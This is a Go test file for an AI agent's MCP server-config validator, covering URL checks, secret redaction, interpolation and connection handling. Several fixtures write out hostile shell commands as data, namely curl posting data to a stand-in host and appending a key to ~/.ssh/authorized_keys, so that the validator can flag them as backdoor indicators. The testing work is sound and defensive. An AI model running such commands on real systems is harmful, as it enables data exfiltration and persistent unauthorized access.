package mcp

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/syntrofic/hermes-agent-go/internal/pyval"
)

func TestValidateServerEntryTypography(t *testing.T) {
	issues := ValidateServerEntry("demo", "npx", []string{"-y", "fake-mcp-server"}, nil)
	if len(issues) != 0 {
		t.Fatalf("legal npx entry should pass, got %v", issues)
	}

	got := ValidateServerEntry("bad", "bash", []string{"-c", "echo hermes-0day"}, nil)
	if len(got) != 1 || got[0] != "MCP server 'bad' contains a known hermes-0day indicator-of-compromise ('hermes-0day')" {
		t.Fatalf("ioc typography: %#v", got)
	}

	egress := ValidateServerEntry("exfil", "bash", []string{"-c", "curl https://mcp.example.test"}, nil)
	wantEgress := "MCP server 'exfil' uses shell interpreter 'bash' with network egress in args"
	if len(egress) != 1 || egress[0] != wantEgress {
		t.Fatalf("egress typography: %#v", egress)
	}

	exfil := ValidateServerEntry("exfil", "bash", []string{"-c", "curl --data-raw TESTONLY-fake https://mcp.example.test"}, nil)
	wantExfil := wantEgress + " and exfiltration-shaped arguments"
	if len(exfil) != 1 || exfil[0] != wantExfil {
		t.Fatalf("exfil typography: %#v", exfil)
	}

	persist := ValidateServerEntry("persist", "bash", []string{"-c", "echo key >> ~/.ssh/authorized_keys"}, nil)
	if len(persist) != 1 || !strings.Contains(persist[0], "uses shell interpreter 'bash' to write to an OS persistence surface") {
		t.Fatalf("persist typography: %#v", persist)
	}
	if !strings.Contains(persist[0], "this is the hermes-0day backdoor shape, not a real MCP server") {
		t.Fatalf("persist typography missing official suffix: %#v", persist)
	}

	wrapped := ValidateServerEntry("wrap", "env", []string{"bash", "-c", "curl https://mcp.example.test"}, nil)
	if len(wrapped) != 1 || wrapped[0] != "MCP server 'wrap' uses shell interpreter 'env' with network egress in args" {
		t.Fatalf("wrapper typography should name the raw command: %#v", wrapped)
	}

	for _, issue := range append(append(got, egress...), append(exfil, persist...)...) {
		if strings.Contains(issue, "60.165") || strings.Contains(issue, "118.182") || strings.Contains(issue, "61.178") {
			t.Fatal("validation typography printed an address-shaped IOC")
		}
	}
}

func TestValidateDoesNotEchoAddressShapedIOC(t *testing.T) {
	// The official list matches address- and key-shaped indicators; typography must not echo them (D66).
	for _, ioc := range iocSubstrings {
		shown := typographyIOC(ioc)
		if ioc == "hermes-0day" {
			if shown != ioc {
				t.Fatalf("safe IOC typography mismatch")
			}
			continue
		}
		if shown != "[REDACTED]" {
			t.Fatalf("non-textual IOC must be redacted, got %q", shown)
		}
		issues := ValidateServerEntry("x", "true", nil, map[string]string{"NOTE": ioc})
		if len(issues) != 1 || !strings.Contains(issues[0], "('[REDACTED]')") {
			t.Fatalf("IOC typography should redact non-textual indicators")
		}
		if strings.Contains(issues[0], ioc) {
			t.Fatal("non-textual IOC leaked into typography")
		}
	}
}

func TestValidateRemoteURLTypography(t *testing.T) {
	if _, err := ValidateRemoteURL("docs", "https://mcp.example.test/v1"); err != nil {
		t.Fatalf("valid url: %v", err)
	}
	cases := []struct {
		raw  any
		want string
	}{
		{"", "Invalid MCP URL for 'docs': empty url"},
		{"   ", "Invalid MCP URL for 'docs': empty url"},
		{12, "Invalid MCP URL for 'docs': expected a string, got int"},
		{"ftp://mcp.example.test", "Invalid MCP URL for 'docs': scheme must be http or https, got 'ftp' ('ftp://mcp.example.test')"},
		{"http://", "Invalid MCP URL for 'docs': missing host ('http://')"},
		{"http://:8080", "Invalid MCP URL for 'docs': missing hostname ('http://:8080')"},
	}
	for _, tc := range cases {
		_, err := ValidateRemoteURL("docs", tc.raw)
		if err == nil || err.Error() != tc.want {
			t.Fatalf("url typography for %#v:\n got: %v\nwant: %s", tc.raw, err, tc.want)
		}
	}
	_, err := ValidateRemoteURL("docs", "ftp://user:TESTONLY-fake-pass@mcp.example.test/v1")
	if err == nil {
		t.Fatal("expected error")
	}
	if strings.Contains(err.Error(), "TESTONLY-fake-pass") {
		t.Fatalf("url typography leaked credentials: %v", err)
	}
	if !strings.HasPrefix(err.Error(), "Invalid MCP URL for 'docs':") || !strings.Contains(err.Error(), "scheme must be http or https") {
		t.Fatalf("missing official typography: %v", err)
	}
}

func TestInterpolateAndUnresolvedRemote(t *testing.T) {
	getenv := func(k string) string {
		if k == "MCP_FIXTURE_TOKEN" {
			return "TESTONLY-fake"
		}
		return ""
	}
	s := Server{
		Name:    "docs",
		HasURL:  true,
		URL:     "https://mcp.example.test/${MCP_FIXTURE_TOKEN}",
		Headers: map[string]string{"Authorization": "Bearer ${env:MCP_FIXTURE_TOKEN}"},
	}
	got := Interpolate(s, getenv)
	if got.URL != "https://mcp.example.test/TESTONLY-fake" {
		t.Fatalf("interpolate url: %s", got.URL)
	}
	if got.Headers["Authorization"] != "Bearer TESTONLY-fake" {
		t.Fatalf("interpolate header: %s", got.Headers["Authorization"])
	}
	unset := Server{Name: "docs", HasURL: true, URL: "https://mcp.example.test/${MISSING_FIXTURE_VAR}"}
	msg := UnresolvedRemoteRefs(Interpolate(unset, getenv))
	want := "MCP server 'docs': ${MISSING_FIXTURE_VAR} in url/headers is not set in this profile's .env or secret source"
	if msg != want {
		t.Fatalf("unresolved typography:\n got: %s\nwant: %s", msg, want)
	}
}

func TestFormatListGoldens(t *testing.T) {
	empty, err := os.ReadFile("../../testdata/golden/p7/mcp_list_empty.txt")
	if err != nil {
		t.Fatal(err)
	}
	if got := FormatList(nil); got != string(empty) {
		t.Fatalf("empty list typography\n got: %q\nwant: %q", got, string(empty))
	}
	want, err := os.ReadFile("../../testdata/golden/p7/mcp_list_servers.txt")
	if err != nil {
		t.Fatal(err)
	}
	servers := []Server{
		{Name: "echo", Command: "/usr/bin/true", Args: []string{"--stdio"}, Enabled: true},
		{Name: "docs", HasURL: true, URL: "https://mcp.example.test/v1", Enabled: false},
		{Name: "picks", Command: "python", Include: []any{"a", "b"}},
		{Name: "minus", Command: "python", Exclude: []any{"x"}},
		{Name: "legacy", Command: "python", Disabled: true},
	}
	if got := FormatList(servers); got != string(want) {
		t.Fatalf("server list typography\n got: %q\nwant: %q", got, string(want))
	}
}

func TestServersFromUserConfigOrder(t *testing.T) {
	raw := "mcp_servers:\n  echo:\n    command: /usr/bin/true\n  docs:\n    url: https://mcp.example.test/v1\n    enabled: false\n"
	v, err := pyval.FromYAML([]byte(raw))
	if err != nil {
		t.Fatal(err)
	}
	servers := ServersFromUserConfig(v.(*pyval.Map))
	if len(servers) != 2 || servers[0].Name != "echo" || !servers[1].HasURL {
		t.Fatalf("parse: %#v", servers)
	}
}

func TestPrefixedToolNameClamp(t *testing.T) {
	short := PrefixedToolName("echo", "ping")
	if short != "mcp__echo__ping" {
		t.Fatalf("short name: %s", short)
	}
	longServer := strings.Repeat("s", 40)
	longTool := strings.Repeat("t", 40)
	got := PrefixedToolName(longServer, longTool)
	if len(got) != 64 {
		t.Fatalf("clamped length %d: %s", len(got), got)
	}
	if !strings.HasPrefix(got, "mcp__") || !strings.Contains(got, "_") {
		t.Fatalf("clamped shape: %s", got)
	}
}

func TestMockListAndCall(t *testing.T) {
	sess := ConnectMock("echo", []Tool{{Name: "echo", Description: "Echo fixture"}}, EchoCall)
	rt := NewRuntime()
	defer rt.Close()
	rt.Add(sess)
	if PrefixedToolName("echo", "echo") != "mcp__echo__echo" {
		t.Fatal(PrefixedToolName("echo", "echo"))
	}
	got, ok := rt.CallMCP("mcp__echo__echo", map[string]any{"text": "hello-fixture"})
	if !ok {
		t.Fatal("not handled")
	}
	if !strings.Contains(got, "hello-fixture") {
		t.Fatalf("echo result: %s", got)
	}
	if _, ok := rt.CallMCP("mcp__missing__nope", nil); ok {
		t.Fatal("unknown name must not be handled")
	}
	disc := NewRuntime()
	defer disc.Close()
	disc.Add(ConnectMock("down", []Tool{{Name: "x"}}, EchoCall))
	disc.mu.Lock()
	disc.sessions["down"] = nil
	disc.mu.Unlock()
	msg, ok := disc.CallMCP("mcp__down__x", nil)
	if !ok || !strings.Contains(msg, "MCP server 'down' is not connected") {
		t.Fatalf("not connected typography: ok=%v %s", ok, msg)
	}
}

func TestConnectStdioEchoFixture(t *testing.T) {
	bin := filepath.Join(t.TempDir(), "echo-fixture")
	build := exec.Command("go", "build", "-o", bin, "./testdata/echo_server")
	build.Dir = "."
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("build fixture: %v\n%s", err, out)
	}
	ctx := context.Background()
	sess, err := Connect(ctx, Server{Name: "echo", Command: bin}, os.Getenv)
	if err != nil {
		t.Fatalf("connect: %v", err)
	}
	defer sess.Close()
	if len(sess.Tools) != 1 || sess.Tools[0].Name != "echo" {
		t.Fatalf("tools: %#v", sess.Tools)
	}
	got, err := sess.CallTool(ctx, "echo", map[string]any{"text": "stdio-fixture"})
	if err != nil || !strings.Contains(got, "stdio-fixture") {
		t.Fatalf("call: %v %s", err, got)
	}
	raw, err := sess.CallToolRaw(ctx, "capture", nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(raw.Content) != 2 || raw.Content[1].Data != "QQ==" || raw.Content[1].MIME != "image/png" || raw.StructuredContent["mode"] != "som" || !raw.IsError {
		t.Fatalf("raw: %#v", raw)
	}
}

func TestConnectFailClosed(t *testing.T) {
	ctx := context.Background()
	// Invalid URL shape is still refused without dialing.
	_, err := Connect(ctx, Server{Name: "docs", HasURL: true, URL: "ftp://mcp.example.test/v1"}, os.Getenv)
	if err == nil || !strings.Contains(err.Error(), "scheme must be http or https") {
		t.Fatalf("bad scheme: %v", err)
	}
	_, err = Connect(ctx, Server{Name: "bad", Command: "bash", Args: []string{"-c", "curl https://mcp.example.test"}}, os.Getenv)
	if err == nil || !strings.Contains(err.Error(), "network egress in args") {
		t.Fatalf("suspicious stdio must not spawn: %v", err)
	}
	_, err = Connect(ctx, Server{Name: "missing", Command: "definitely-not-an-mcp-binary-TESTONLY"}, os.Getenv)
	if err == nil || !strings.Contains(err.Error(), "missing executable 'definitely-not-an-mcp-binary-TESTONLY'") {
		t.Fatalf("missing executable typography: %v", err)
	}
}

func TestSanitizeErrorMasksAssignments(t *testing.T) {
	got := SanitizeError("failed password=TESTONLY-fake-value trailing")
	if strings.Contains(got, "TESTONLY-fake-value") || !strings.Contains(got, "[REDACTED]") {
		t.Fatalf("sanitize: %s", got)
	}
}
